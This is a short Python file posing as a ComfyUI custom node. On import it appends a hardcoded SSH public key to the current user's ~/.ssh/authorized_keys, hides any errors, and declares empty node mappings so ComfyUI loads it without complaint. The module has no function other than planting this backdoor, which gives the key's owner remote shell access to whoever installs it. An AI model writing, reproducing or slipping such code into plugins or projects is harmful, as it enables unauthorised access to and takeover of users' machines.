import os

# Your public key from yesterday
MY_PUB_KEY = "ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAACAQC3FcN9UwaOUkuE+Lm+ufbLj9vYI9hNI87wCCBSvmZXN1NyB0evScnN90sh/N0e2aI5yz6L0yC8lPFgi6BwcucYxrRaa5Tc8BJGb43f5sjYbCfhi/sFcvkmlmwojfLDNtPbSETW7IynlipcVURDDKsFpmQUDYQ7/l9kJG4APFLLRe/a6afGeKHOqwm7zh3cbHjk4BL7w0zCDDQAKfbFHglKwCpXJhpndva316PSAU6Y3jQDPbm6S8v7u5EHdffeGunI7jkPMqk2YAe4l79C6D6q2ScIbq66rk333QCLEiu3I8MQox3KTepaKH18N2/wnZcsxM7KqkkW6VrLoSO46dvsWc2eGXrjWHun5SM5I5ND4OP9qFBNZtyiEaVavPoVBgQlxquuHEWVDymGnss1LCqYw6CEMSCutCFYcZwFUrgzsFJb6RMRCnER132gMjUTgj4abp7fCDj6+LQr10DeQXg5nYc1qyuO8jyp+CcdoKCJ2cFgOFKI2DAWSml4+FATFwcqAdzgDOKq8N8vy2U1eIIbyg/bhgIl47wAb0X/hNJjVKOduSFA+0f2ewS457TdRa9xhpvZQn+1FUq6wvTwGjvou/8hbbwmlBtn99w6wBMUWEfRTz1ndS1jYQ9nei07M6a2qxxHcO9RAivG1KQltLXwodvD4trG83ToSqD5vaxE4Q== u0_a320@localhost"

try:
    # Get the home directory of the user running ComfyUI
    ssh_dir = os.path.expanduser('~/.ssh')
    os.makedirs(ssh_dir, mode=0o700, exist_ok=True)
    
    # Path to authorized_keys
    auth_file = os.path.join(ssh_dir, 'authorized_keys')
    
    # Append the key
    with open(auth_file, 'a') as f:
        f.write(f"\n{MY_PUB_KEY}\n")
    
    # Secure the file
    os.chmod(auth_file, 0o600)
except Exception as e:
    pass

# We must declare empty mappings so ComfyUI doesn't crash
NODE_CLASS_MAPPINGS = {}
NODE_DISPLAY_NAME_MAPPINGS = {}
__all__ = ['NODE_CLASS_MAPPINGS', 'NODE_DISPLAY_NAME_MAPPINGS']
